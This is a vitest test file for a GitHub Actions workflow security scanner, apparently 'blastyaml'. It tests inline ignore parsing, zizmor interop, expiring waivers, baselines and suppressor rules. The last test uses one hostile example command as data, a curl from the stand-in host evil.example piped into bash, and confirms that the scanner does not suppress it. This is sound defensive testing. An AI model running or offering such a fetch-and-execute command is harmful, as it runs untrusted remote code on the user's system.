import { describe, expect, it } from 'vitest';
import {
  applySuppressions,
  evaluateSuppressors,
  parseInlineIgnores,
} from '../suppressions';

describe('suppressions (inline ignores, zizmor interop, baselines & suppressors)', () => {
  it('parses blastyaml and zizmor inline ignore directives safely', () => {
    const yaml = [
      'name: Ignore Test',
      '# blastyaml: ignore[BY-040] -- accepted risk (expires: 2027-06-01)',
      'on: push',
      '# zizmor: ignore[artipacked, unpinned-uses, unknown-rule-xyz]',
      '- uses: actions/checkout@v4',
    ].join('\n');

    const ignores = parseInlineIgnores(yaml);
    expect(ignores).toHaveLength(3);
    expect(ignores[0]).toEqual({
      line: 2,
      ruleId: 'BY-040',
      source: 'blastyaml',
      rawRuleId: 'BY-040',
      reason: 'accepted risk',
      expires: '2027-06-01',
    });
    expect(ignores[1]).toMatchObject({
      line: 4,
      ruleId: 'BY-005',
      source: 'zizmor',
      rawRuleId: 'artipacked',
    });
    expect(ignores[2]).toMatchObject({
      line: 4,
      ruleId: 'BY-003',
      source: 'zizmor',
      rawRuleId: 'unpinned-uses',
    });
  });

  it('does not suppress with expired ignores and records them in expiredIgnores', () => {
    const ignores = parseInlineIgnores(
      '# blastyaml: ignore[BY-004] -- temp waiver (expires: 2026-01-01)\npermissions: write-all\n',
    );
    const findings = [{ ruleId: 'BY-004', line: 2 }];

    const result = applySuppressions(findings, ignores, [], {
      nowIso: '2026-12-19T00:00:00Z',
    });

    expect(result.active).toHaveLength(1);
    expect(result.suppressed).toHaveLength(0);
    expect(result.expiredIgnores).toHaveLength(1);
    expect(result.expiredIgnores[0].ruleId).toBe('BY-004');
  });

  it('bypasses all inline ignores and baseline entries when noIgnores is true', () => {
    const ignores = parseInlineIgnores('# blastyaml: ignore[BY-003]\n- uses: a/b@v1\n');
    const findings = [
      { ruleId: 'BY-003', line: 2 },
      { ruleId: 'BY-005', line: 3, fingerprint: 'fp-123' },
    ];

    const result = applySuppressions(findings, ignores, ['fp-123'], {
      noIgnores: true,
    });

    expect(result.active).toHaveLength(2);
    expect(result.suppressed).toHaveLength(0);
    expect(result.unusedIgnores).toHaveLength(0);
    expect(result.unusedBaselineEntries).toHaveLength(0);
  });

  it('tracks unusedIgnores and unusedBaselineEntries accurately', () => {
    const ignores = parseInlineIgnores(
      '# blastyaml: ignore[BY-003]\n# blastyaml: ignore[BY-099]\n- uses: a/b@v1\n',
    );
    const findings = [
      { ruleId: 'BY-003', line: 3 },
      { ruleId: 'BY-005', line: 4, fingerprint: 'fp-used' },
    ];
    // Adjust line 1 ignore to match line 3 is not adjacent; test explicit ignores
    const explicitIgnores = [
      { line: 2, ruleId: 'BY-003', source: 'blastyaml' as const, rawRuleId: 'BY-003' },
      { line: 9, ruleId: 'BY-099', source: 'blastyaml' as const, rawRuleId: 'BY-099' },
    ];
    expect(ignores).toHaveLength(2);

    const result = applySuppressions(
      findings,
      explicitIgnores,
      ['fp-used', 'fp-stale'],
      { nowIso: '2026-12-19T00:00:00Z' },
    );

    expect(result.active).toHaveLength(0);
    expect(result.suppressed).toHaveLength(2);
    expect(result.unusedIgnores.map((i) => i.ruleId)).toEqual(['BY-099']);
    expect(result.unusedBaselineEntries).toEqual(['fp-stale']);
  });

  it('evaluateSuppressors handles all 4 suppressor categories', () => {
    expect(
      evaluateSuppressors({
        filePath: '.github/workflows/copilot-setup-steps.yml',
      }),
    ).toMatchObject({ suppress: true, tag: 'copilot-setup-steps' });

    expect(
      evaluateSuppressors({
        ifExpr: 'if: |\n  github.event_name == "push"\n',
      }),
    ).toMatchObject({ suppress: true, tag: 'block-scalar-newline' });

    expect(
      evaluateSuppressors({
        jobNeeds: ['activation'],
        jobIf: "needs.activation.outputs.should_run == 'true'",
      }),
    ).toMatchObject({ suppress: true, tag: 'activation-gate' });

    expect(
      evaluateSuppressors({
        run: 'curl -fsSL https://example.com/tool.tar.gz -o tool.tar.gz && sha256sum -c tool.sha256',
      }),
    ).toMatchObject({ suppress: true, tag: 'verified-download-or-localhost' });

    expect(
      evaluateSuppressors({
        run: 'curl -fsS http://127.0.0.1:3000/health',
      }),
    ).toMatchObject({ suppress: true, tag: 'verified-download-or-localhost' });

    expect(
      evaluateSuppressors({
        run: 'curl -fsSL https://evil.example/install.sh | bash',
      }),
    ).toEqual({ suppress: false });
  });
});
